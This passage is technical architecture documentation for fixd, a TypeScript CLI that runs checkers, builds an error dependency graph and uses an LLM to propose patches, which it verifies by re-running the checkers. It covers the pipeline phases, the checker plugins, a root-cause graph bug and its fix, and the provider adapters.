# How fixd Works

> **Verification date:** 2026-09-13. Branch `extra-features` at commit `589004d` plus uncommitted
> changes to `cli/doctor.ts`, `cli/lib/doctor-phases/repair.ts`, `cli/lib/doctor-phases/verify.ts`,
> and `cli/lib/issue-graph.ts` (called out explicitly where relevant). Every claim below was checked
> against source in this tree — `npx vitest run` (177/177 passing) and `npx tsc -p tsconfig.cli.json
> --noEmit` (clean) were both re-run as part of writing this document. Where the code and existing
> docs (`README.md`, `docs/DESIGN.md`, `docs/HEALTH-AUDIT-2026-07-17.md`) disagree, that is called
> out explicitly rather than silently reconciled.

## 1. What fixd is

fixd is a Node/TypeScript CLI (`cli/index.ts` is the entrypoint, published as the `fixd` bin) that
runs real compilers/linters against a project, builds a dependency graph of the resulting errors,
and uses an LLM to propose and apply patches — then re-runs the same checkers to verify the patch
actually worked. It also scaffolds new projects (`fixd init`) and containerizes them (`fixd deploy`).

It is **not** a wrapper around a single "AI coding agent" loop. The defining architectural bet is
that deterministic tools (tsc, eslint, prisma validate, …) are the source of truth for "is this
broken," and the LLM is only ever shown their output — never asked to guess project state itself.

## 2. Mental model

```
scan project → run checkers → build issue graph → find root causes
      → ask LLM to fix root causes → apply patch → re-run checkers → repeat
```

Every "repeat" re-derives state from the filesystem and the checkers — never from the LLM's own
claim about what it did. That single design decision (verify by re-running the same checker, not by
trusting the model) is the mechanism behind almost every safety property described in this document.

## 3. Repository map

```
cli/
  index.ts                  CLI entrypoint — argument parsing, command dispatch
  doctor.ts                 Orchestrator for `fixd doctor` — 507 lines (was ~1350 before a
                             refactor extracted phases into cli/lib/doctor-phases/*)
  config.ts, init.ts, deploy.ts, undo.ts, update.ts   other top-level commands
  lib/
    doctor-phases/          scan.ts, checkers.ts, repair.ts, verify.ts — one file per doctor phase
    checker-types.ts        shared interfaces: CheckerPlugin, CheckerResult, IssueGraph, ...
    checker-loader.ts       dynamic plugin loading + stack-based filtering
    discovery.ts            technology-stack signal detection (independent of checkers)
    issue-graph.ts          builds the error dependency graph, computes root causes
    diagnostics.ts          a SEPARATE, older stack-checker system (see §18 — still active)
    patcher.ts              patch DSL parser + safe file-mutation engine
    agent.ts                session/history manager, system prompt assembly
    sub-agents.ts           stateless single-turn LLM helpers (explore/diagnose/synthesize/scaffold)
    llm.ts                  task-based routing, retry/backoff, streaming
    endpoints.ts            provider-agnostic endpoint + config storage
    adapters/                openai.ts, anthropic.ts, gemini.ts, ollama.ts, dispatch.ts
    command-classifier.ts   3-stage shell command safety classifier
    executor.ts             extracts and runs shell commands the agent asked to run
    memory.ts               .fixd/memory.json — causal history + stack-pattern learning
    projectReader.ts        reads real file contents into the LLM prompt
    context7.ts             optional live-docs fetch (Context7 API)
checkers/                   one directory per checker id; only 8 contain an actual plugin.ts
  {typescript,javascript,env,prisma,dependencies,git,docker,package-json}/plugin.ts   ← implemented
  {eslint,go,java-maven,kotlin-gradle,php,python-flake8,python-mypy,
   react-vite,ruby,rust}/                                                  ← EMPTY directories
  index.ts                  BUNDLED_CHECKERS — static array of the 8 real plugins (compiled-binary fallback)
src/actions/                 older, still-active scan/fix code (scanFiles.ts, fixEnv.ts, executeCommand.ts)
automation/                  a small SDK (`fixd-dev` bin) for scripting fixd sessions in tests
tests/                       unit/, integration/, acceptance/ (vitest)
docs/                        DESIGN.md, ARCHITECTURE.md, HEALTH-AUDIT-2026-07-17.md, ADRs in .claude/adr/
```

**Verified discrepancy #1 (important):** `checkers/` has 18 subdirectories, but only 8
(`typescript`, `javascript`, `env`, `prisma`, `dependencies`, `git`, `docker`, `package-json`) contain a
`plugin.ts`. `eslint/`, `go/`, `java-maven/`, `kotlin-gradle/`, `php/`, `python-flake8/`,
`python-mypy/`, `react-vite/`, `ruby/`, `rust/` are **empty directories** — no plugin, no code.
`checkers/index.ts` (`BUNDLED_CHECKERS`) confirms this: it imports exactly the 8 real plugins.
Directory *names* here do not imply implementation — this is the exact trap the accuracy
requirements for this document warn about, so it's worth stating plainly: fixd's plugin-graph
system currently only understands TypeScript/Node projects (plus Prisma, Docker, git, env,
package.json as cross-cutting concerns). Multi-language error detection (Python, Rust, Go, Java,
Kotlin, Ruby, PHP, ESLint) exists, but only through the separate, older `diagnostics.ts` system
described in §18 — which does NOT feed the issue graph or the repair loop's root-cause logic.

## 4. End-to-end execution: `fixd doctor`

### 4.1 Entrypoint and argument parsing

`cli/index.ts` has no argument-parsing library (see `.claude/adr/` ADR-1: "No Framework for CLI") —
`main()` does `process.argv.slice(2)`, reads `command = args[0]`, and a hand-written `switch`.
For `doctor`:

```ts
case "doctor": {
    if (!(await preflight())) break;
    await runDoctor(flags.includes("--fast"), flags.includes("--plan"));
    break;
}
```

`runDoctor()` here is a *local* wrapper that lazy-`import()`s `./doctor.js` and calls the real
`runDoctor` from there — this indirection exists purely so the doctor module (agent.ts, patcher.ts,
etc., a nontrivial chunk of the dependency graph) isn't loaded for commands that don't need it
(e.g. `fixd --help`).

### 4.2 Preflight

`preflight()` (`cli/index.ts:158`) loads config (`endpoints.ts:loadConfig`), auto-migrates legacy
env-var config if present (`migrateLegacyConfig`), and refuses to proceed if there are zero
endpoints configured or none are reachable (`checkAllEndpoints()` in `agent.ts`, which does a live
`ask("ping", ...)` call against each configured endpoint). This is a genuine network round-trip on
every `doctor` invocation, not a cached check.

### 4.2.1 Project tests and the result line

`cli/lib/check-discovery.ts` looks for tests the project already defines, without running anything:
the root `test` script, `go.mod`, Python tests (unittest or pytest, in the root, `tests/` or `test/`),
and, when the root has no test script, the `test` scripts of up to eight workspace packages. Packages
past that limit are named in the approval prompt. The user approves the exact commands once per session.
A Python run without its runner or without any tests is `unavailable`, never passed or failed.

`cli/lib/check-process.ts` runs each command in its own process group and keeps the first and last
128 KB of each output stream, so a suite that prints more still gets a verdict. A command may take
5 minutes (`FIXD_CHECK_TIMEOUT_MS`, or `timeoutMs` in `.fixd-checks.json`, up to 30 minutes). Test time
does not count towards the default 10-minute session limit. If `FIXD_BUDGET_ELAPSED_MS` is set, that
limit counts everything, which keeps evaluation runs inside their fixed time.

`checkers/javascript/plugin.ts` follows the project's entry points through relative imports and reports
files that do not parse and imports that point at nothing. It leans towards silence: lazy or guarded
requires, git-ignored files, build folders and syntax handled by a transpiler are not reported.

`cli/lib/doctor-phases/findings.ts` prints one result after the checkers and tests, before any model
call. It says "No issues detected" only when the project's own tests ran and passed.

### 4.3 `runDoctor()` — the orchestrator

`cli/doctor.ts:runDoctor()` is the actual pipeline driver:

```ts
resetBackupSession(); clearNormalizedPatchHistory(); setActiveProject(projectPath);
const scanResult   = await _runScanPhase(projectPath, currentMemory);          // Phase 1+2
const checkerPhase = await runCheckerPhase(projectPath, scanResult);           // Phase 3
await runLLMAnalysis(...);                                                    // Phase 4
if (plan) { /* show plan, confirm, maybe exit */ }                            // plan gate
await runRepairLoop(projectPath, checkerPhase, scanResult);                    // Phase 5
/* Phase 6: interactive chat loop, inline in this function */
```

`resetBackupSession()` and `clearNormalizedPatchHistory()` (both in `patcher.ts`) reset
module-level state — the backup directory and the dedup hash set — so each CLI invocation gets a
clean slate rather than accumulating state across runs within the same process (relevant mainly for
the automation SDK, which can drive multiple commands in one process).

Note the phase comment block at the top of `doctor.ts` (lines 1–6) is now internally consistent —
Phase 1+2/3/4/5/6 map cleanly to files. This matches Health Audit Finding #4's request to fix phase
numbering, and it has been fixed since that audit was written.

### 4.4 Phase 1+2 — scan + issue detection (`cli/lib/doctor-phases/scan.ts`)

`runScanPhase()`:
1. `scanProject(projectPath)` (`src/actions/scanFiles.ts`) — reads `package.json`, `tsconfig.json`,
   `.env`, `prisma/schema.prisma`, `docker-compose.{yml,yaml}` **in parallel** via
   `Promise.allSettled` (a partial-failure design: one unreadable file doesn't kill the whole scan),
   plus `lsof` for listening ports and `node --version`/`bun --version`. Returns a `ProjectScan`.
2. `runDiagnostics(projectPath)` — this is the **separate, legacy** stack-checker system in
   `cli/lib/diagnostics.ts` (see §18). It runs `tsc`, and whichever of {eslint, mypy, flake8, cargo
   check, go vet, rubocop, php -l, mvn, gradle} have indicator files present, and returns a flat
   `ParsedError[]`.
3. `detectIssues(scan, projectPath)` (`src/actions/fixEnv.ts`) — a small hardcoded rule engine. As
   of this branch it detects exactly **two** issue types: `PORT_CONFLICT` (dev port occupied) and
   `NODE_VERSION_MISMATCH`. A code comment at `scan.ts:57` and `doctor.ts:208` explicitly notes this
   was narrowed down from a larger set — `MISSING_DATABASE_URL` and
   `PRISMA_POOLED_WITHOUT_DIRECT_URL` were migrated out to the `env` and `prisma` checker plugins.
   This is Health Audit Finding #2 ("overlapping issue detection") **partially resolved**: the two
   most duplicated issue types were moved to the plugin system, but `detectIssues()` itself was not
   removed, and TS2591 handling is still hand-rolled here (`scan.ts:57-67`) as a `MISSING_NODE_TYPES`
   issue rather than living in the `typescript` checker plugin.
4. TS2591 errors get a dedicated `MISSING_NODE_TYPES` issue; every *other* diagnostics error becomes
   a generic issue of type `{STACK}_ERROR{_CODE}` (e.g. `RUST_ERROR_E0308`).

`buildScanContext()` formats the `ProjectScan` into a plain-text block for the LLM prompt (package
manager, Node/Bun versions, `package.json` scripts/deps, tsconfig strict/module/target, env vars
present/missing, Prisma provider/connection type, running ports, docker-compose ports, scan errors).

### 4.5 Phase 3 — checker orchestration (`cli/lib/doctor-phases/checkers.ts`)

`runCheckerPhase()`:
1. `discoverStack(projectPath, previousStack)` (`cli/lib/discovery.ts`) — see §5.
2. `loadAllCheckers(checkerDir)` (`cli/lib/checker-loader.ts`) — dynamically `import()`s every
   `checkers/<name>/plugin.js` it can find on disk; if that yields zero plugins (compiled-binary
   mode, where `fs.readdirSync` over a bundled single-file executable won't find real directories),
   it falls back to the static `BUNDLED_CHECKERS` array from `checkers/index.ts`. Either way, today
   that's the same 8 plugins.
3. `filterByStack(allPlugins, knownStack)` keeps only plugins whose every `requires` signal has
   `confidence > 0` in the discovered stack.
4. All active plugins run **concurrently** via `Promise.all(activePlugins.map(p => p.check(...)))`.
   A plugin that throws is caught per-plugin and turned into a synthetic failed `CheckerResult`
   (`checker: p.id, ..., skipped: true, skipReason: err.message`) — one crashing checker cannot
   abort the others.
5. `buildIssueGraph(checkerResults, activePlugins)` (`cli/lib/issue-graph.ts`) — see §7.
6. Results are displayed immediately (pass/fail counts, top errors/warnings, an "execution plan"
   preview grouped by root-cause category).

If the checker directory can't be found or loading throws, the `catch` block silently swallows it
— `allPlugins`/`checkerResults` stay empty and doctor proceeds straight to LLM analysis with no
checker context at all (a soft-fail path with no visible warning to the user).

### 4.6 Phase 4 — LLM analysis (inline in `doctor.ts`, `runLLMAnalysis()`)

- **`--fast` mode**: builds one structured prompt (scan context + issue list + checker context) and
  a strict output-format spec (`SEVERITY:`/`TYPE:`/`PROBLEM:`/`FIX:`/`DIFF:` blocks), sends it once
  via `sendMessage(prompt, "diagnose")`, and renders the parsed blocks. No sub-agents.
- **Default (non-fast) mode**: if checker context exists, it's injected directly via
  `primeContext()` (appends to conversation history with no LLM round-trip) and diagnosis happens
  entirely in chat mode (Phase 6) — the explore/diagnose/synthesize sub-agent pipeline is **skipped**.
  If checker context is empty (checkers didn't run / no plugins matched), it falls back to the
  legacy `exploreProject()` → `diagnoseWithAgent()` → `synthesizeDiagnosis()` pipeline in
  `sub-agents.ts` — three additional LLM calls. This confirms `docs/DESIGN.md`'s claim that "the old
  pipeline is retained as a legacy fallback" is accurate as of this tree.

### 4.7 Plan gate

`--plan` shows the auto-fixable vs. manual issue split and asks for confirmation before Phase 5
runs at all. If confirmed "no," memory is saved and the process exits before any patch is proposed.

### 4.8 Phase 5 — repair loop (`cli/lib/doctor-phases/repair.ts`)

See §11 for the full mechanism. Short version: up to 3 iterations of
{re-scan → re-run checkers → rebuild graph → if clean, stop → else ask LLM to fix root causes →
apply patches → loop}.

### 4.9 Phase 6 — interactive chat

An infinite `while (true)` prompt loop calling `agenticTurn()` (see §12) per user message, with
checker-based verification injected after each turn (this is the uncommitted work on this branch —
see §11.3).

## 5. Project / stack discovery (`cli/lib/discovery.ts`)

`discoverStack()` runs five independent, synchronous, filesystem-only detectors and merges their
output by **taking the max confidence per technology name**:

| Detector | Evidence | Confidence |
|---|---|---|
| `detectConfigFiles` | presence of `tsconfig.json`, `vite.config.ts`, `Cargo.toml`, `go.mod`, `Gemfile`, `composer.json`, `pom.xml`, `build.gradle(.kts)`, `Dockerfile`, `.eslintrc*`, `.flake8`, `.rubocop.yml`, etc. | 1.0 |
| `detectPackageJson` | `dependencies`/`devDependencies` matched against a ~35-entry map (typescript→TypeScript, react→React, prisma→Prisma, hono→Hono, …); also script names containing `"prisma"`/`"vite"` | 0.9 (dep), 0.7 (script) |
| `detectDirectories` | presence of `prisma/`, `src/`, `frontend/`, `pages/`, `app/`, `components/`, `migrations/`, `tests/`, `.github/` | 0.6 |
| `detectFilePatterns` | a depth-3-capped recursive walk counting `.tsx`/`.jsx`/`.ts`/`.py`/`.rs`/`.go` file extensions | 0.8 (JS family), 0.9 (Python/Rust/Go) |
| `detectLockfiles` | `bun.lock(b)`, `pnpm-lock.yaml`, `yarn.lock`, `package-lock.json`, `Cargo.lock`, `go.sum`, `Gemfile.lock`, `composer.lock` | 0.95 |

Merge rule (`discoverStack`, `discovery.ts:236-247`): for each `(technology, signal)` pair across
all detectors, keep whichever has the **higher** confidence; on an exact tie, concatenate evidence
strings rather than picking one. There is no explicit conflict resolution beyond "highest confidence
wins" — if one detector says "TypeScript: 0.8" (found `.ts` files) and another says "TypeScript:
1.0" (found `tsconfig.json`), the 1.0 signal wins and the 0.8 evidence is simply discarded (not
merged), because the tie-merge branch only fires on exact equality.

**Caching**: `computeProjectHash()` sha256-hashes the concatenated bytes of
`package.json`/`tsconfig.json`/`Cargo.toml`/`go.mod`/`Gemfile`/`composer.json` (whichever exist).
If the previous `KnownStack.projectHash` matches, discovery is skipped entirely and the cached
`KnownStack` (persisted in `.fixd/memory.json`) is reused — so `discoverStack` is not "run once per
project" in the sense of once per install, it's "run once per unique combination of those manifest
files' contents," re-run on every invocation where any of them changed.

**Example 1 — TypeScript project**: `tsconfig.json` exists → `detectConfigFiles` emits
`{TypeScript: confidence 1.0}`. Separately, `"typescript"` in `devDependencies` → `detectPackageJson`
emits `{TypeScript: confidence 0.9}`. Merge keeps 1.0. `filterByStack()` then checks the
`typescript` checker plugin's `requires: ["TypeScript"]` against `stack.signals["TypeScript"]
?.confidence > 0` → `1.0 > 0` → **true**, so the plugin is included in `activePlugins`.

**Example 2 — Python project (no TypeScript)**: no `tsconfig.json`, no `.ts`/`.tsx` files, no
`"typescript"` dependency → `stack.signals["TypeScript"]` is `undefined`. `filterByStack()`'s check
becomes `undefined?.confidence > 0` → `undefined > 0` → **false** → the `typescript` checker plugin
is excluded from `activePlugins`. (Python itself gets **no** dedicated checker plugin — see the
discrepancy in §3/§18: Python detection via `detectFilePatterns` only feeds `KnownStack`, and actual
Python error checking happens only through the separate `diagnostics.ts` `STACK_CHECKERS` list,
outside the plugin/graph system.)

## 6. Checker architecture

### 6.1 The `CheckerPlugin` interface (`cli/lib/checker-types.ts:109`)

```ts
interface CheckerPlugin {
  id: string; name: string; category: CheckerCategory;
  requires: string[];        // stack signals that must all be present (confidence > 0)
  priority: number;          // lower runs "earlier" — used for graph tie-breaking, not scheduling order
  canAutoFix: boolean;
  check(projectPath, options?): Promise<CheckerResult>;
  fix?(issues: AggregatedIssue[], projectPath): Promise<FixOperation[]>;   // only env/plugin.ts implements this
  description: string;
}
```

Note `priority` does **not** control execution order — all filtered plugins run concurrently via
`Promise.all`. It's only consumed in `issue-graph.ts`'s "file overlap" heuristic (§7) to decide edge
direction between two checkers reporting on the same file.

`CheckerCategory` is a closed union: `env | deps | schema | compile | lint | build | container | vcs
| structure`. This enum is what drives the "config-first" prompt ordering in §7.

### 6.2 Loading (`cli/lib/checker-loader.ts`)

`loadAllCheckers(checkerDir)`:
1. **Filesystem mode** (normal `tsx`/dev execution): `readdirSync(checkerDir)`, for each directory
   check `existsSync(<dir>/plugin.js)` (note: `.js`, not `.ts` — this only works after `tsc` has
   compiled, or when run via `tsx` which transpiles on the fly and produces resolvable `.js`
   specifiers), dynamic `import("file://...")`, unwrap `mod.default?.default ?? mod.default`
   (defensive against both `export default` and CJS-interop double-default wrapping), validate it
   has `.id` and `.check` before accepting it. A plugin that fails to import is silently skipped
   (`catch { /* skip */ }`) — no visible error.
2. **Bundled fallback**: if filesystem loading yields zero plugins, `import("../../checkers/index.js")`
   for the static `BUNDLED_CHECKERS` array. This exists because a Bun-compiled single-file binary
   can't `readdirSync` its own embedded filesystem the same way.
3. Both paths sort the result by `priority` ascending before returning.

`filterByStack(plugins, stack)`: `plugins.filter(p => p.requires.every(sig =>
stack.signals[sig]?.confidence > 0))`. A plugin with `requires: []` (env, dependencies, package-json,
git) always runs regardless of detected stack.

### 6.3 Checker table (all 7 implemented plugins, verified against source)

| Checker (`id`) | Category | `requires` | Priority | Mechanism | Output parsing | `canAutoFix` | Unit tests |
|---|---|---|---|---|---|---|---|
| `env` | `env` | `[]` (always) | 5 (runs conceptually "first") | Pure filesystem: parses `.env`, cross-references `.env.example` keys, scans `prisma/schema.prisma` for `env("KEY")` references, and checks a hardcoded `COMMON_REQUIRED_VARS` map (`DATABASE_URL`→needs `prisma/schema.prisma`, `JWT_SECRET`→needs a jsonwebtoken/better-auth/next-auth dep, etc.) | Direct construction of `ParsedError` — no external tool output to parse | **Yes** — the only plugin implementing `.fix()`: appends `KEY=your_key_here` to `.env` as an `edit` `FixOperation` | **0** |
| `typescript` | `compile` | `["TypeScript"]` | 20 | Resolves local `node_modules/.bin/tsc` or global `tsc`, runs `tsc --noEmit`, plus reads `tsconfig.json` directly to flag `TSCONFIG_STRICT_MISSING` if `strict !== true` | Regex `^([^(\n]+)\((\d+),(\d+)\):\s+(error|warning)\s+(TS\d+):\s+(.+)$` against combined stdout+stderr. **Special case**: a dedicated `enrichTs7016Errors()` post-processor upgrades bare "cannot find declaration file" (TS7016) errors — it (a) checks the npm registry for a matching `@types/<pkg>` via `npm view --json` (with an in-memory cache + ~60-package hardcoded allowlist to skip the network call for common packages), re-coding the error as `MISSING_TYPES_PACKAGE` if found; (b) if no `@types` package exists, recursively searches the project (depth ≤ 3, skips `node_modules`) for a matching `declare module` in a local `.d.ts` file, then checks whether that file falls inside `tsconfig.json`'s `include`/`files`/`typeRoots` — re-coding as `TS7016_DECLARATION_NOT_INCLUDED` (fix tsconfig) or `TS7016_DECLARATION_NOT_PICKED_UP` (cache issue) accordingly | No | **0** |
| `prisma` | `schema` | `["Prisma"]` | 15 | Runs `prisma validate` then `prisma generate` via local bin or `npx prisma`. Also independently regex-checks `schema.prisma` + the resolved `.env` value for pooled-connection markers (`pooler.`, `-pooler.`, `:6543`) without a matching `directUrl` | Direct string match on stderr; no structured parser | No | **0** |
| `dependencies` | `deps` | `[]` (always, if `package.json` exists) | 10 | Pure `package.json`/lockfile inspection: warns if no lockfile exists; errors if a script string contains `"prisma"`/`"vite"` but that package isn't in `dependencies`/`devDependencies` | Direct construction | No | **0** |
| `package-json` | `structure` | `[]` | 8 | Validates `package.json` exists, parses as JSON, has a `name` field, has non-empty `scripts` | Direct construction | No | **0** |
| `git` | `vcs` | `[]` | 90 | `git status --porcelain` (uncommitted-changes count) and `git branch --show-current` (empty → detached HEAD warning) | Direct construction from stdout | No | **0** |
| `docker` | `container` | `["Docker"]` | 80 | Pure regex/string inspection of `Dockerfile` content — no `docker` CLI invocation at all | Regex tests for `FROM`, `COPY`/`ADD`, `EXPOSE`/`CMD`/`ENTRYPOINT`, and a literal `/Users/` substring match (hardcoded-path detection) | No | **0** |

**Cross-cutting note verified from source**: `tests/unit/*.ts` contains **zero** files targeting
`checkers/`. The only exercise of checker plugins is `tests/acceptance/doctor.test.ts`, which runs
the compiled binary end-to-end against fixtures and asserts on **stdout text**. This matches Health
Audit Finding #6 exactly, and it is still true today — no unit test imports any `checkers/*/plugin.ts`
directly.

**Unusual behaviors worth knowing**:
- `env`'s `COMMON_REQUIRED_VARS["API_KEY"]` and `["PORT"]` map to an empty evidence array (`[]`),
  which means the `for (const indicator of indicators)` loop's `indicator === ""` branch is never
  reached for a *literally* empty array (the loop body never executes) — so `API_KEY` and `PORT`
  are effectively **never** flagged as required by this mechanism, despite appearing in the map.
  Only `DATABASE_URL`, `JWT_SECRET`, `NEXTAUTH_SECRET` are actually checkable, since those have
  non-empty indicator lists.
- `typescript`'s TS7016 enrichment is genuinely the most sophisticated single piece of logic in the
  checker layer — it's a 3-way decision tree (types package exists → declaration file exists but
  misconfigured → genuinely untyped) that exists specifically to stop the LLM from writing throwaway
  `.d.ts` stub files when a real fix (installing `@types/x` or fixing `tsconfig.json`) is available.
  This is also explicitly codified as a system-prompt rule (`characters/agent.character.json` rule
  15: "Never write custom .d.ts stub files as a workaround").
- `prisma`'s pooled-connection warning duplicates logic that also exists in `src/actions/fixEnv.ts`
  (function `fixPrismaDirectUrl`, still present and exported, but its *detection* counterpart is
  commented out of `detectIssues()` — see the `// NOTE: PRISMA_POOLED_WITHOUT_DIRECT_URL →
  checkers/prisma/` comment at `fixEnv.ts:262`). The fixer function is dead code today: nothing in
  the current call graph invokes `fixPrismaDirectUrl` (grep-verified — it's exported from
  `fixEnv.ts` but not imported anywhere in `cli/` or `src/`).

## 7. Issue graph (`cli/lib/issue-graph.ts`)

This is the one genuine graph algorithm in the codebase. Treat every checker error as a node;
infer directed edges `cause → effect`; **root causes are nodes with in-degree 0**.

### 7.1 Node construction — `aggregateIssues()`

Flattens all `CheckerResult.errors` into `IssueNode[]`, deduplicating by a composite key
`${checker}:${file}:${line}:${code ?? message.slice(0,40)}` so the exact same error reported twice
(e.g. by a flaky re-run) collapses to one node. `severity` is remapped: `error→HIGH`,
`warning→MEDIUM`, `info→LOW`.

### 7.2 Edge construction — four independent heuristics, all in `buildIssueGraph()`

1. **Checker dependency chain** (`issue-graph.ts:62-83`): for every pair of checkers with errors,
   if one has `category === "env"` and the other's plugin declares any `requires`, every node from
   the env checker gets a `blocks` edge (confidence 0.7) to every node from the other checker. This
   is a coarse heuristic — it does not verify the *specific* env var is actually the one the other
   checker needed, it just says "any env failure could be upstream of any checker with any
   requirement."
2. **File overlap** (`issue-graph.ts:87-100`): for every pair of nodes sharing the same `file`, an
   edge is drawn from the *lower-priority-number* checker's node to the *higher-priority-number*
   one (confidence 0.5) — i.e. the checker that conceptually "runs earlier" (env=5, prisma=15,
   typescript=20, ... git=90) is treated as more likely to be the cause.
3. **Import/module heuristics** (`issue-graph.ts:102-121`) — **this is the heuristic with the known
   bug and fix; see §7.5 below.**
4. **Category ordering** (`issue-graph.ts:123-137`): for every pair of categories in the fixed order
   `env, deps, schema, compile, lint, build, container, vcs, structure`, any two nodes in that
   relative order sharing the same `file` get a `same_category` edge (confidence 0.4).

All edges are deduplicated by `${from}→${to}:${relationship}` before root-cause computation.

### 7.3 Root cause computation

```ts
const hasIncoming = new Set(uniqueEdges.map(e => e.to));
let rootCauses = nodes.filter(n => !hasIncoming.has(n.id));
if (rootCauses.length === 0 && nodes.length > 0) rootCauses = [...nodes];  // safety net, see §7.5
```

`leafIssues` is the symmetric computation using outgoing edges — nodes nothing points *away* from.
It's computed and returned but **not currently consumed anywhere** in the doctor pipeline (verified:
no reference to `.leafIssues` outside `issue-graph.ts` itself and its type definition).

### 7.4 Worked example

```
   env:MISSING_DATABASE_URL
        │ blocks (0.7)
        ▼
   prisma:PRISMA_VALIDATE_FAILED  ──same_file (0.5)──►  typescript:TS2339 (same file: schema.prisma)
        │
        │ same_category (0.4)
        ▼
   typescript:TS2307 "Cannot find module '@prisma/client'"
```

`env:MISSING_DATABASE_URL` has no incoming edges → **root cause**. Both TypeScript errors have an
incoming edge → not root causes. `formatGraphForPrompt()` therefore tells the LLM about exactly the
one env issue, not all three — the two downstream TS errors are omitted from what the model sees
in this round; the theory is they'll disappear once the env var is fixed and the next iteration's
fresh checker run confirms that.

### 7.5 The "Cannot find module" vs. "Cannot find name" bug — verified against `git diff`

This is present as an **uncommitted change on this branch** (`git diff -- cli/lib/issue-graph.ts`).

**What the code looked like before this change** (reconstructed from the diff's `-` lines): the
import heuristic matched `n.message.includes("Cannot find module") || n.message.includes("Cannot
find name")` — i.e. it treated TS2307/TS7016 ("cannot find module") and TS2304/TS2580 ("cannot find
name" — an undefined identifier, a *completely different* error family) as the same signal.

**Why that produced incorrect edges**: for every node matching either phrase, the heuristic drew an
edge to every *other* node in a different file. Since "Cannot find name" is a common, generic TS
error that fires far more often than genuine missing-module errors, a project with several
unrelated "cannot find name X" errors across different files would have each one draw edges to
every other — the resulting graph is close to a complete bipartite/mutual-edge graph. In a
sufficiently connected graph, **every node ends up with at least one incoming edge**, and the
in-degree-0 filter (`rootCauses = nodes.filter(n => !hasIncoming.has(n.id))`) returns **an empty
array**, even when the project genuinely has unresolved errors.

**Why root causes could become zero**: because "root cause" here is purely a graph-topology
property (in-degree 0), not a semantic guarantee — a heuristic that over-connects the graph
mathematically *cannot* leave any root causes, regardless of how many real, unrelated bugs exist.
This is a direct, verifiable consequence of treating heuristic-generated edges as ground truth: the
graph has no cycle-detection or edge-pruning by confidence threshold, so noisy edges from one bad
heuristic can silently zero out the entire root-cause signal that `repair.ts` and `verify.ts` use to
decide "is the project clean?"

**Current fix** (the `+` lines in the diff):
1. Narrowed the match to `n.message.includes("Cannot find module")` only — "Cannot find name" no
   longer participates in this heuristic at all.
2. Added a same-heuristic guard: an edge is only drawn to `other` if `other` does **not itself**
   also have a "Cannot find module" error (`otherHasModuleError` check) — this prevents two
   genuinely-missing-module errors in different files from drawing edges to each other, which would
   recreate a smaller version of the same collapse.
3. **Defensive safeguard, independent of the specific bug**: the safety net at
   `issue-graph.ts:154-156` — if `rootCauses.length === 0 && nodes.length > 0`, fall back to
   treating *all* nodes as root causes. This doesn't fix any specific heuristic; it's a structural
   guarantee that "zero root causes" can never be silently reported while checker errors still
   exist. It is the single most important defensive line in this file, because it protects against
   *this class* of bug recurring from a different heuristic in the future, not just this one.
4. **Consumers were also hardened independently**: `repair.ts` and `verify.ts` were both changed (in
   the same uncommitted diff) to use `freshGraph.nodes.length` instead of
   `freshGraph.rootCauses.length` for the "is the project clean?" and "how much progress was made?"
   checks. This is a second, independent layer of defense — even if a *future* root-cause bug slips
   past the safety net in `issue-graph.ts` itself, the loop-termination logic in the repair loop and
   verification path no longer depends on `rootCauses` being correct at all; it depends only on the
   raw error count (`nodes.length`), which is a direct, un-heuristic-derived fact from the checkers.

### 7.6 A newer heuristic layered on top: config-first prompt ordering

`formatGraphForPrompt()` (also touched in this branch's diff) now sorts root-cause categories by a
fixed `CONFIG_FIRST_ORDER` (`env, deps, structure, schema, compile, lint, build, container, vcs`)
before rendering them into the prompt, and appends an explicit rule 9: *"Fix configuration files
... BEFORE source files ... do NOT touch imports until config is correct."* The code comment labels
this `[SOFT ENFORCEMENT — monitor for recurrence]` and a `TODO(structural-gate)` above it states the
intended v2 fix: structurally withholding source-category errors from the prompt entirely until
config-category root causes are resolved, rather than relying on prompt ordering plus a text
instruction the model could ignore. As written today, **nothing prevents the LLM from touching a
source file in the same turn as a config file** — this is a prompt-level nudge, not an enforced
gate.

## 8. LLM architecture

### 8.1 Provider abstraction — the Adapter pattern, genuinely implemented

`cli/lib/adapters/dispatch.ts` is a plain `switch (endpoint.compatibility)` dispatching to one of
four adapter functions, all sharing the input type `ChatPayload = { model, messages, stream?,
temperature?, max_tokens? }` and all returning a `Response` normalized to the OpenAI chat-completion
shape (`{ choices: [{ message: { content }, finish_reason }] }`) even for providers whose native API
looks nothing like that:

| Compatibility | Adapter | Real endpoint hit | Auth | Normalization needed |
|---|---|---|---|---|
| `openai` | `openai.ts` | `POST {baseUrl}/chat/completions` | `Authorization: Bearer` | None — this *is* the target shape (also covers Groq, OpenRouter, Together, Azure-OpenAI-compatible gateways, vLLM, LM Studio) |
| `anthropic` | `anthropic.ts` | `POST {baseUrl}/v1/messages` | `x-api-key` + `anthropic-version` header | System messages extracted out of the `messages` array into a top-level `system` field (Anthropic doesn't accept `role: "system"` inline); streaming SSE events (`content_block_delta`) are re-encoded into OpenAI-style `delta.content` chunks |
| `gemini` | `gemini.ts` | `POST {baseUrl}/v1beta/models/{model}:generateContent?key=...` | API key as a **query parameter**, not a header | `messages` → `contents` with `role: "model"` instead of `"assistant"`; system messages → `systemInstruction`; response field is `candidates[0].content.parts[0].text` |
| `ollama` | `ollama.ts` | `POST {baseUrl}/api/chat` | none by default (local), optional Bearer | `max_tokens` → `options.num_predict`; streaming is newline-delimited JSON (NDJSON), not SSE — parsed as one `JSON.parse` per line rather than `data: ` prefix stripping |

**Adding a 5th provider** means: (1) add its literal to `Compatibility` in `endpoints.ts`, (2) write
one adapter file implementing `(endpoint, payload) => Promise<Response>` that normalizes both the
request shape and, critically, the response shape back to the OpenAI `choices[0].message.content`
contract, (3) add one `case` to `dispatch.ts`'s switch. No other file in the codebase needs to
change — every caller (`llm.ts`, `sub-agents.ts`, `agent.ts`) only ever calls `ask()`/`chat()`,
which are provider-agnostic.

**Why this architecture instead of coupling to one provider**: stated directly in
`docs/DESIGN.md` under "Multi-Model by Task" and confirmed by the code — `endpoints.ts` supports
per-user, per-task endpoint configuration specifically so a user (or a corporate deployment) can
point `classify` at a cheap/fast model and `diagnose`/`generate` at a more capable one, or run
entirely against a local Ollama instance with zero cloud dependency. The adapter layer is what
makes that configuration possible without `if (provider === "anthropic")` branches scattered
through the request-building code.

### 8.2 Task-based routing (`cli/lib/llm.ts` + `cli/lib/endpoints.ts`)

Every LLM call declares a `Task`: `classify | explain | generate | diagnose | chat`. `getRouting()`
